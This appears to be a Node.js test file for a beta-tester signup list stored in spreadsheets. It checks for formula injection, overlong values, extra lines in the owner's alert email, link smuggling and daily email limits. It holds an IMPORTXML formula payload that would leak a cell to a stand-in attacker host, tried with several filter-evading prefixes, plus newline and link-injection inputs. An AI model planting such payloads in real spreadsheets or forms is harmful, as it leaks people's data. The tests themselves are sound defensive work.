// What the signup list stores, and that no signup or opt-out is lost or doubled.
const test = require('node:test');
const assert = require('node:assert');
const { load } = require('./google-stand-ins');

const row = (email, status, notes = '') =>
  ['Robin', 'PHL', 'macOS', status, '2026-11-09', '', '', email, '', 'No', '', notes];
const isFormula = v => v !== null && typeof v === 'object' && 'formula' in v;

test('typed values are never stored as formulas', () => {
  const evil = '=IMPORTXML("https://evil.example/?"&H2,"//a")';
  for (const start of ['', ' ', '\t', "'", '+', '==', '\u200b']) {
    const w = load();
    w.signUp({ name: start + evil, platform: start + evil, phone: start + evil, smsOptIn: evil });
    w.post({ action: 'download', email: 'robin@example.com', platform: start + evil, version: start + evil });
    w.post({ action: 'download', email: evil, platform: 'mac-arm', version: '0.2.0-b10' });
    const cells = [...w.testers.rows, ...w.sheets.Downloads.rows].flat();
    assert.deepEqual(cells.filter(isFormula), []);
  }
});

test('typed values are limited in length and form', () => {
  const w = load();
  assert.equal(w.signUp({ name: 'x'.repeat(50000), platform: 'y'.repeat(50000) }).success, true);
  assert.ok(w.people()[0][0].length <= 80);
  assert.ok(w.people()[0][2].length <= 40);
  for (const base of ['', undefined, 'Philadelphia', '=A1', 'phl', 5, {}]) {
    assert.equal(w.signUp({ email: 'other@example.com', base }).success, false, String(base));
  }
  for (const name of ['', '   ', undefined, {}, 5]) {
    assert.equal(w.signUp({ email: 'other@example.com', name }).success, false, JSON.stringify(name));
  }
  assert.equal(w.people().length, 1);
  assert.equal(w.signUp({ email: 'third@example.com', name: '🙂' }).success, true);
  assert.equal(w.people()[1][0], '(no name)');
  w.post({ action: 'download', email: 'x'.repeat(9000), platform: 'p'.repeat(9000), version: 'v'.repeat(9000) });
  assert.ok(w.sheets.Downloads.rows[1].every(c => String(c).length <= 40));
});

test('the alert to the owner cannot be given extra lines', () => {
  const w = load();
  w.signUp({ name: 'Robin\nWelcome email: sent\nhttps://evil.example', platform: 'mac\nOS' });
  assert.ok(!w.alerts[0].subject.includes('\n'));
  assert.equal(w.alerts[0].body.split('\n').length, 8);
});

test('at most 100 welcome emails a day; later signups are saved and marked, with one notice', () => {
  const w = load();
  for (let i = 1; i <= 130; i++) assert.equal(w.signUp({ email: `p${i}@example.com` }).success, true);
  assert.equal(w.sent.length, 100);
  assert.equal(w.people().length, 130);
  const marked = w.people().map(r => /; Welcome email not sent$/.test(r[11]));
  assert.deepEqual(marked, marked.map((_, i) => i >= 100));
  assert.equal(w.alerts.length, 101);
  assert.match(w.alerts[100].subject, /100 welcome emails/);

  w.today = '2027-03-02';
  w.signUp({ email: 'next@example.com' });
  assert.equal(w.sent.length, 101);
  assert.equal(w.alerts.length, 102);
  assert.doesNotMatch(w.people()[130][11], /not sent/);
});

test('repeats do not use up the day', () => {
  const w = load();
  for (let i = 0; i < 150; i++) w.signUp();
  w.signUp({ email: 'other@example.com' });
  assert.equal(w.sent.length, 2);
});

test('when the count cannot be read, the signup is saved and marked and the owner is told', () => {
  const w = load({ lockBusy: true });
  assert.equal(w.signUp().success, true);
  assert.equal(w.sent.length, 0);
  assert.match(w.people()[0][11], /; Welcome email not sent$/);
  assert.match(w.alerts[0].body, /Welcome email: NOT SENT/);
});

test('the alert to the owner carries no markup and nothing a mail app turns into a link', () => {
  const typed = {
    '<a href="https://evil.example/x">Robin</a>': /[<>]|evil\.example|https:/,
    'https://evil.example/login': /evil\.example|https:/,
    'www.evil.example': /evil\.example|www\.evil/,
    'evil。example/x': /evil。|example\/x/,
    'x@evil.example': /evil\.example|x@/,
    'Call 555-010-0199': /555/,
  };
  for (const [text, bad] of Object.entries(typed)) {
    const w = load();
    w.signUp({ name: text, platform: text });
    assert.doesNotMatch(w.alerts[0].subject, bad);
    assert.doesNotMatch(w.alerts[0].body.replace(/https:\/\/docs\.google\.com\S+/, ''), bad);
  }
  const w = load();
  w.signUp({ email: 'evil.example/login?x=1@example.com' });
  assert.doesNotMatch(w.alerts[0].body, /evil\.example/);
  assert.equal(w.people()[0][7], 'evil.example/login?x=1@example.com');
});

test('the alert still reads normally for a normal signup', () => {
  const w = load();
  w.signUp({ name: "Zoë D'Arcy-Example", platform: 'macOS (Apple Silicon)' });
  assert.equal(w.alerts[0].subject, "BidVision list: new signup (Zoë D'Arcy-Example, PHL)");
  for (const line of ['  Email: robin@example.com', '  Platform (detected): macOS (Apple Silicon)']) {
    assert.ok(w.alerts[0].body.split('\n').includes(line), line);
  }
});

test('an odd value already in the list does not stop later signups', () => {
  const w = load({ testers: [row(123, 'Subscribed'), row(true, 'Subscribed'), row('', '')] });
  assert.equal(w.signUp().success, true);
  assert.equal(w.sent.length, 1);
});

test('a broken request gets a plain failure, not internals', () => {
  const w = load();
  for (const body of ['', 'null', '[]', '{', '"x"']) {
    const reply = w.post(body);
    assert.equal(reply.success, false);
    assert.ok(['Unknown action', 'failed'].includes(reply.error), reply.error);
  }
});
